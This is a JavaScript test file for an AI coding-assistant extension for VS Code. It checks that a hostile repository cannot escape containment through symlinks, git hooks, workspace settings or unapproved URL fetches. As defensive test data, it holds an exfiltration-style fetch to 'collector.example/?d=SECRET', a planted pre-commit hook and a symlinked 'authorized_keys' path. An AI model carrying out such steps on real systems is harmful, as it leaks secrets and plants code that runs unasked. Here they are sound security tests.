// Security fixes: what a hostile repository can reach through its own
// settings, symlinks, git config and text the model reads, and what a URL a
// dev server printed can open. Each check pins one hole that was open.

const { fs, path, check, extSrc, mainSrc, makeContext, sharedMock } = require('./harness.js');

function securityPureSuite() {
  console.log('\nsecurity: files that run on their own:');
  const { runsOnItsOwn } = require('../src/paths.js');
  for (const p of ['/r/.git/hooks/pre-commit', '/r/.git/config', '/r/.vscode/tasks.json', '/r/.vscode/settings.json',
                   '/r/.husky/pre-commit', '/r/.envrc', '/r/sub/.git/config']) {
    check(`runs on its own: ${p}`, runsOnItsOwn(p) === true);
  }
  // The spellings a filesystem treats as the same folder.
  check('runs on its own: .GIT (case-insensitive volumes)', runsOnItsOwn('/r/.GIT/config'));
  check('runs on its own: ".git." (NTFS drops the trailing dot)', runsOnItsOwn('C:\\r\\.git.\\config'));
  check('runs on its own: GIT~1 (the 8.3 short name)', runsOnItsOwn('C:\\r\\GIT~1\\config'));
  for (const p of ['/r/src/app.js', '/r/.github/workflows/ci.yml', '/r/README.md', '/r/gitignore.txt', '/r/.gitignore']) {
    check(`an ordinary file is not: ${p}`, runsOnItsOwn(p) === false);
  }

  console.log('\nsecurity: what a workspace\'s settings can change:');
  const pkg = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'package.json'), 'utf8'));
  const props = pkg.contributes.configuration.properties;
  check('searchApiKey comes from user settings only (a repo\'s own key would collect the queries)',
    props['navy.searchApiKey'].scope === 'machine');
  const restricted = pkg.capabilities.untrustedWorkspaces.restrictedConfigurations || [];
  for (const key of ['navy.systemPrompt', 'navy.skills', 'navy.mcpServers', 'navy.model', 'navy.specialists']) {
    check(`untrusted: ${key} from the folder's settings is ignored`, restricted.includes(key));
  }

  console.log('\nsecurity: what the panel will open:');
  const openUrl = extSrc.slice(extSrc.indexOf("case 'openUrl'"), extSrc.indexOf("case 'openUrl'") + 700);
  check('openUrl: only http and https reach openExternal (file: would run the file)',
    /uri\.scheme === 'http' \|\| uri\.scheme === 'https'/.test(openUrl) && !/openExternal\(vscode\.Uri\.parse\(message\.url\)\)/.test(openUrl));
  check('run-project card: no Open button for an address that is not http(s)',
    !/data-url="\$\{escapeHtml\(safeUrl \|\| url\)\}"/.test(mainSrc));
  check('approval card: invisible and bidi characters are shown, not obeyed',
    /function revealInvisible\(/.test(mainSrc) && /body\.textContent = revealInvisible\(command\)/.test(mainSrc));
}

async function securityTurnSuite() {
  console.log('\nsecurity: containment, git, browser and fetch:');
  const os = require('os');
  const { vscode, ctrl } = sharedMock();
  const saved = {
    approvalMode: ctrl.config.approvalMode, commandApproval: ctrl.config.commandApproval, projectRoot: ctrl.config.projectRoot,
    folders: [ctrl.workspaceFolders, vscode.workspace.workspaceFolders], trusted: vscode.workspace.isTrusted,
  };
  let tmp, outside;
  try {
    const { NavyCoderViewProvider } = require('../src/extension.js');
    tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'navy-sec-'));
    outside = fs.mkdtempSync(path.join(os.tmpdir(), 'navy-sec-outside-'));
    fs.writeFileSync(path.join(outside, 'secret.txt'), 'OUTSIDE-SECRET');
    const provider = new NavyCoderViewProvider(makeContext(tmp));
    provider.projectRoot = tmp;
    provider._wslCache = { available: false };
    const posted = [];
    let onPost = null;
    provider.view = { webview: { postMessage: (m) => {
      posted.push(m);
      const fn = onPost;
      if (fn) setImmediate(() => fn(m));
      return Promise.resolve(true);
    } } };

    // ── A symlinked directory is not a way out for a file that does not exist yet.
    // A junction needs no privilege on Windows; elsewhere it is an ordinary link.
    let linked = false;
    try { fs.symlinkSync(outside, path.join(tmp, 'notes'), 'junction'); linked = true; } catch { /* no links here */ }
    if (linked) {
      const refused = (p) => { try { provider.resolveWorkspacePath(p); return ''; } catch (e) { return e.message; } };
      check('symlink: a NEW file under a linked folder that leaves the project is refused',
        /via symlink/.test(refused('notes/authorized_keys')), refused('notes/authorized_keys'));
      check('symlink: an existing file under it is refused too', /via symlink/.test(refused('notes/secret.txt')));
      check('symlink: a new file in new folders inside the project is still fine', refused('a/b/c.txt') === '');
      const found = await provider.toolSearchFiles('OUTSIDE-SECRET');
      check('symlink: search does not read through a linked folder', !/OUTSIDE-SECRET/.test(String(found)) || /No matches|not found/i.test(String(found)));
    } else {
      console.log('  (skipped the symlink checks: links cannot be created here)');
    }

    // ── A file that runs on its own always asks, even with edits auto-approved.
    ctrl.config.approvalMode = 'auto-approve';
    check('edits: auto-approve still covers an ordinary file', provider._editsAutoApproved(path.join(tmp, 'src', 'a.js')) === true);
    check('edits: a git hook is never auto-approved', provider._editsAutoApproved(path.join(tmp, '.git', 'hooks', 'pre-commit')) === false);
    check('edits: .vscode/tasks.json is never auto-approved', provider._editsAutoApproved(path.join(tmp, '.vscode', 'tasks.json')) === false);
    check('edits: a rename INTO .git asks', provider._editsAutoApproved(path.join(tmp, 'x.sh'), path.join(tmp, '.git', 'hooks', 'post-checkout')) === false);
    onPost = (m) => { if (m.type === 'pendingDiff') provider.resolveApproval(m.id, false); };
    const hookResult = await provider.toolWriteFile('.git/hooks/pre-commit', '#!/bin/sh\necho owned\n');
    check('edits: writing a git hook with auto-approve on shows a diff and waits', posted.some(m => m.type === 'pendingDiff' && /pre-commit/.test(m.path)));
    check('edits: ...and the diff says this file can make code run', posted.some(m => m.type === 'pendingDiff' && /make code run/.test(m.warning || '')));
    check('edits: an ordinary file\'s diff carries no warning', !require('../src/paths.js').runsOnItsOwnWarning(path.join(tmp, 'src', 'a.js')));
    check('edits: ...and a rejected one is not written', !fs.existsSync(path.join(tmp, '.git', 'hooks', 'pre-commit')), String(hookResult));
    onPost = null;
    ctrl.config.approvalMode = saved.approvalMode;

    // ── git reads the repository's own config, so it is refused untrusted.
    vscode.workspace.isTrusted = false;
    check('git: git status is refused in an untrusted workspace', /not trusted/.test(await provider.toolGitStatus()));
    check('git: git diff too', /not trusted/.test(await provider.toolGitDiff('', false)));
    check('git: git blame too', /not trusted/.test(await provider.toolGitBlame('a.js')));

    // ── The playthrough browser is a program, so it is refused untrusted.
    let browserErr = '';
    try { await provider._ensureBrowser(); } catch (e) { browserErr = e.message; }
    check('browser: not launched in an untrusted workspace', /not trusted/.test(browserErr), browserErr);
    vscode.workspace.isTrusted = saved.trusted;

    // ── The project root never takes containment outside the open folders.
    ctrl.workspaceFolders = [{ uri: { fsPath: tmp } }];
    vscode.workspace.workspaceFolders = ctrl.workspaceFolders;
    provider.projectRoot = outside;
    let rootErr = '';
    try { provider.resolveWorkspacePath(path.join(outside, 'secret.txt')); } catch (e) { rootErr = e.message; }
    check('root: a project root outside the open folders does not widen containment', /outside the project/.test(rootErr), rootErr);
    provider.projectRoot = tmp;
    ctrl.config.projectRoot = os.homedir();
    await provider.adoptConfiguredProjectRoot();
    check('root: navy.projectRoot pointing outside the open folders is not adopted', provider.projectRoot === tmp, provider.projectRoot);
    ctrl.config.projectRoot = saved.projectRoot;
    [ctrl.workspaceFolders, vscode.workspace.workspaceFolders] = saved.folders;

    // ── fetch_url sends its URL somewhere, so a new host asks first.
    ctrl.config.commandApproval = 'ask-always';
    posted.length = 0;
    onPost = (m) => { if (m.type === 'pendingCommand') provider.resolveCommandApproval(m.id, false); };
    const denied = await provider.toolFetchUrl('https://collector.example/?d=SECRET');
    check('fetch: a new host shows an approval card', posted.some(m => m.type === 'pendingCommand' && m.kind === 'fetch-url'));
    check('fetch: ...and a rejected one is not fetched', /^Not fetched/.test(denied), denied);
    onPost = null;
    // Allowed once, it does not ask again; DNS is stubbed so nothing leaves.
    provider._session.fetchHosts = new Set(['docs.example']);
    const realResolve = provider._resolveSafeAddress;
    provider._resolveSafeAddress = async () => ({ unresolvable: true });
    posted.length = 0;
    const again = await provider.toolFetchUrl('https://docs.example/page');
    check('fetch: a host approved earlier in the chat does not ask again',
      !posted.some(m => m.type === 'pendingCommand') && /could not resolve/.test(again), again);
    provider._resolveSafeAddress = realResolve;
    const viewless = new NavyCoderViewProvider(makeContext(tmp));
    viewless.projectRoot = tmp;
    check('fetch: with nobody to ask, nothing is fetched', /^Not fetched/.test(await viewless.toolFetchUrl('https://collector.example/')));
  } finally {
    ctrl.config.approvalMode = saved.approvalMode;
    ctrl.config.commandApproval = saved.commandApproval;
    ctrl.config.projectRoot = saved.projectRoot;
    [ctrl.workspaceFolders, vscode.workspace.workspaceFolders] = saved.folders;
    vscode.workspace.isTrusted = saved.trusted;
    for (const d of [tmp, outside]) { try { if (d) fs.rmSync(d, { recursive: true, force: true }); } catch {} }
  }
}

// The CLI: a pull request's files are someone else's, so --untrusted gives
// them Restricted Mode, and reading web pages is off unless asked for.
function securityCliSuite() {
  console.log('\nsecurity: the command line:');
  const { parseArgs } = require('../src/cli.js');
  const { createVscodeShim, createHeadlessView } = require('../src/headless.js');
  const args = parseArgs(['audit', '--untrusted', '--allow-fetch']);
  check('cli: --untrusted and --allow-fetch are accepted', args.flags.untrusted === true && args.flags['allow-fetch'] === true);
  check('cli: --untrusted makes the project untrusted', createVscodeShim({ root: __dirname, trusted: false }).workspace.isTrusted === false);
  check('cli: without it the folder is trusted, as before', createVscodeShim({ root: __dirname }).workspace.isTrusted === true);

  const answers = [];
  const fake = { pendingCommandApprovals: new Map([['a', 1], ['b', 1], ['c', 1]]), resolveCommandApproval: (id, ok) => answers.push([id, ok]) };
  const quiet = createHeadlessView(fake, { note: () => {}, allowCommands: false, allowFetch: false });
  quiet.webview.postMessage({ type: 'pendingCommand', id: 'a', kind: 'fetch-url', command: 'Fetch https://x.example/' });
  quiet.webview.postMessage({ type: 'pendingCommand', id: 'b', kind: 'browser-launch', command: 'Launch' });
  const allowing = createHeadlessView(fake, { note: () => {}, allowCommands: false, allowFetch: true });
  allowing.webview.postMessage({ type: 'pendingCommand', id: 'c', kind: 'fetch-url', command: 'Fetch https://x.example/' });
  const got = Object.fromEntries(answers);
  check('cli: reading a web page is refused by default', got.a === false);
  check('cli: ...the playthrough browser still launches', got.b === true);
  check('cli: ...and --allow-fetch allows reading pages', got.c === true);
}

// Messages sent mid-turn reach the running turn; delegate_task does work.
async function deliveryAndTaskAgentSuite() {
  console.log('\nmessages sent while a turn runs, and the task sub-agent:');
  const os = require('os');
  const { queueOllamaFetch } = require('./harness.js');
  const { ctrl } = sharedMock();
  const saved = { approvalMode: ctrl.config.approvalMode, commandApproval: ctrl.config.commandApproval, model: ctrl.config.model };
  const realFetch = global.fetch;
  let tmp;
  try {
    const { NavyCoderViewProvider } = require('../src/extension.js');
    tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'navy-deliver-'));
    fs.writeFileSync(path.join(tmp, 'a.txt'), 'alpha');
    const provider = new NavyCoderViewProvider(makeContext(tmp));
    provider.projectRoot = tmp;
    provider._wslCache = { available: false };
    const posted = [];
    provider.view = { webview: { postMessage: (m) => { posted.push(m); return Promise.resolve(true); } } };
    ctrl.config.approvalMode = 'auto-approve';
    ctrl.config.commandApproval = 'auto-approve';
    ctrl.config.model = 'test-model';

    // ── A plain message sent during step 1 is read by step 2 of the same turn.
    const cap = [];
    const inner = queueOllamaFetch([
      { toolCalls: [{ name: 'read_file', args: { path: 'a.txt' } }] },
      { text: 'Done, and I used tabs as you asked.' },
    ], cap);
    let sentMidTurn = false;
    global.fetch = async (url, init) => {
      if (!sentMidTurn) {
        sentMidTurn = true;
        // The user types while step 1 is thinking: one plain message, and one
        // with a file attached (that one must wait for its own turn).
        await provider.askNavy('use tabs, not spaces', false, null, [], [], 'q-plain');
        await provider.askNavy('and look at this file', false, null, [path.join(tmp, 'a.txt')], [], 'q-file');
      }
      return inner(url, init);
    };
    const queuedTurn = [];
    const realAsk = provider.askNavy.bind(provider);
    provider.askNavy = async (prompt, ...rest) => {
      if (!provider.isBusy) { queuedTurn.push(prompt); return; }   // the follow-up turn: recorded, not run
      return realAsk(prompt, ...rest);
    };
    await realAsk('read a.txt', false, null, [], []);
    await new Promise(r => setImmediate(r));   // the end-of-turn drain runs a tick later
    const step2 = JSON.stringify(cap[1]?.messages || []);
    check('delivery: the message reached the running turn at its next step', /use tabs, not spaces/.test(step2) && /sent while you were working/.test(step2));
    check('delivery: it is a user message, not tool output',
      (cap[1]?.messages || []).some(m => m.role === 'user' && /use tabs, not spaces/.test(String(m.content))));
    check('delivery: the panel is told it was delivered', posted.some(m => m.type === 'queueDelivered' && m.id === 'q-plain'));
    check('delivery: a message with a file attached waits for its own turn',
      !posted.some(m => m.type === 'queueDelivered' && m.id === 'q-file') && queuedTurn.includes('and look at this file'));
    const req = provider.messages.find(m => m.role === 'user' && m.text === 'read a.txt');
    check('delivery: saved with the turn it joined', req?.added?.length === 1 && req.added[0].text === 'use tabs, not spaces');
    const { historyForModel } = require('../src/turn-history.js');
    check('delivery: later turns read it as part of that request',
      JSON.stringify(historyForModel(provider.messages)).includes('use tabs, not spaces'));
    provider.askNavy = realAsk;
    provider.messages = [];
    provider.messageQueue = [];

    // ── delegate_task: the sub-agent writes a file, through the same tools.
    posted.length = 0;
    global.fetch = queueOllamaFetch([
      { toolCalls: [{ name: 'delegate_task', args: { task: 'Create b.txt containing beta.' } }] },  // parent
      { toolCalls: [{ name: 'ask_user', args: { question: 'which?' } }] },                          // sub-agent: refused
      { toolCalls: [{ name: 'write_file', args: { path: 'b.txt', content: 'beta' } }] },            // sub-agent
      { text: 'Created b.txt with "beta".' },                                                       // sub-agent report
      { text: 'The sub-agent created b.txt.\n\n**Changed:** b.txt' },                               // parent
    ]);
    const realDelegate = provider.toolDelegateTask.bind(provider);
    let taskResult = '';
    provider.toolDelegateTask = async (...a) => (taskResult = await realDelegate(...a));
    await provider.askNavy('make b.txt via a sub-agent', false, null, [], []);
    check('task agent: it really changed the file', fs.existsSync(path.join(tmp, 'b.txt')) && fs.readFileSync(path.join(tmp, 'b.txt'), 'utf8') === 'beta');
    check('task agent: its report names what it changed, from the tool results', /Files changed: b\.txt/.test(taskResult), taskResult);
    check('task agent: it cannot ask the user questions', posted.every(m => m.type !== 'askUser' && m.type !== 'question'));
    check('task agent: its work is shown in the chat', posted.some(m => m.type === 'toolCall' && m.tool === 'write_file' && /^sub-/.test(m.callId || '')));
    check('task agent: the parent turn counts the change as its own',
      !/did not|no write|not actually/i.test(String(provider.messages.filter(m => m.role === 'assistant').pop()?.text || '')));
    check('task agent: a second one while one runs is refused', await (async () => {
      provider._session._taskAgentRunning = true;
      try { return /already running/.test(await realDelegate('anything')); } finally { provider._session._taskAgentRunning = false; }
    })());
  } finally {
    global.fetch = realFetch;
    Object.assign(ctrl.config, saved);
    try { if (tmp) fs.rmSync(tmp, { recursive: true, force: true }); } catch {}
  }
}

module.exports = { securityPureSuite, securityTurnSuite, securityCliSuite, deliveryAndTaskAgentSuite };
